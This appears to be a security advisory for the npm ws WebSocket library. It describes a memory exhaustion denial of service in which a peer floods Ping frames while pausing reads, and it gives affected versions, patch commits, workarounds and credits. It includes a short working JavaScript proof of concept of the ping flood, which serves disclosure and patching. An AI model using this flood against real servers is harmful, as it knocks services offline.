---
id: "ghsa-37g9-w4hg-h9qr"
title: "GHSA-37g9-w4hg-h9qr: ws: Memory exhaustion DoS via unbounded automatic pong responses"
aliases:
  - "GHSA-37g9-w4hg-h9qr"
  - "CVE-2026-140009"
order: 79738798
ghsa:
  id: "GHSA-37g9-w4hg-h9qr"
  severity: "HIGH"
  published: "2026-12-01T18:12:48Z"
  modified: "2026-12-01T18:12:48Z"
  ecosystems:
    - "npm"
  packages:
    - "ws"
  cwes:
    - "CWE-400"
    - "CWE-770"
---

# GHSA-37g9-w4hg-h9qr: ws: Memory exhaustion DoS via unbounded automatic pong responses

| Field | Value |
| --- | --- |
| Advisory | GHSA-37g9-w4hg-h9qr |
| Aliases | CVE-2026-140009 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-400](https://cwe.mitre.org/data/definitions/400.html), [CWE-770](https://cwe.mitre.org/data/definitions/770.html) |
| Published | 2026-12-01T18:12:48Z |
| Modified | 2026-12-01T18:12:48Z |
| Reviewed by GitHub | 2026-12-01T18:12:48Z |
| Published by NVD | 2026-11-30T22:17:30Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | ws | introduced 0, fixed 5.2.8 |  |
| npm | ws | introduced 6.0.0, fixed 6.2.7 |  |
| npm | ws | introduced 7.0.0, fixed 7.5.14 |  |
| npm | ws | introduced 8.0.0, fixed 8.23.0 |  |

## Details

##### Impact

A malicious peer can flood the other peer with Ping frames while stopping reads, forcing it to buffer Pong frames that are automatically sent in response until memory is exhausted, leading to process termination due to OOM.

##### Proof of concept

```js
import { WebSocket, WebSocketServer } from 'ws';

const wss = new WebSocketServer({ port: 0 }, function () {
  const data = Buffer.alloc(125);
  const { port } = wss.address();
  const ws = new WebSocket(`ws://localhost:${port}`);

  ws.on('open', function () {
    ws.pause();

    (function ping() {
      ws.ping(data, function (err) {
        if (err) return;
        ping();
      });
    })();
  });

  ws.on('error', console.error);
  ws.on('close', function (code, reason) {
    console.log(`client close - code: ${code} reason: ${reason.toString()}`);
  });
});

wss.on('connection', function (ws) {
  ws.on('error', console.error);
  ws.on('close', function (code, reason) {
    console.log(`server close - code: ${code} reason: ${reason.toString()}`);
  });
});
```

##### Patches

The vulnerability was fixed in ws@8.23.0 (https://github.com/websockets/ws/commit/ace7248f685b10a87eff882e66c5b37fbee03d63) and backported to ws@7.5.14 (https://github.com/websockets/ws/commit/718c33c8e1ca09a01403eaddea9119b02a63ccfe), ws@6.2.7 (https://github.com/websockets/ws/commit/8a10a6ad25b04b6a02c56d7237792b7e4ade12b7), and ws@5.2.8 (https://github.com/websockets/ws/commit/560e071478550f1227271b09993caff97753f1a1).

##### Workarounds

In vulnerable versions, the issue can be mitigated by enforcing rate-limiting combined with heartbeats, or by setting the `autoPong` option to `false`, if available.

##### Credits

The vulnerability was responsibly disclosed by multiple reporters:

- [Younghun Ko](https://github.com/koyokr)
- [G0r4ni8](https://github.com/kigma00)
- [fizzbeom](https://github.com/fizzbeom)
- [Huynh Cong Hieu](https://github.com/Drakie14)
- [Joseph Devasia](https://github.com/josephdevasia1)
- [elba.code](https://github.com/apflffhtm)
- [Eshan Singh](https://github.com/R0X4R)
- [Zachariah Mithani](https://github.com/zachariah-mithani)

## References

- WEB: <https://github.com/websockets/ws/security/advisories/GHSA-37g9-w4hg-h9qr>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-140009>
- WEB: <https://github.com/websockets/ws/commit/560e071478550f1227271b09993caff97753f1a1>
- WEB: <https://github.com/websockets/ws/commit/718c33c8e1ca09a01403eaddea9119b02a63ccfe>
- WEB: <https://github.com/websockets/ws/commit/8a10a6ad25b04b6a02c56d7237792b7e4ade12b7>
- WEB: <https://github.com/websockets/ws/commit/ace7248f685b10a87eff882e66c5b37fbee03d63>
- PACKAGE: <https://github.com/websockets/ws>
- WEB: <https://github.com/websockets/ws/releases/tag/5.2.8>
- WEB: <https://github.com/websockets/ws/releases/tag/6.2.7>
- WEB: <https://github.com/websockets/ws/releases/tag/7.5.14>
- WEB: <https://github.com/websockets/ws/releases/tag/8.23.0>
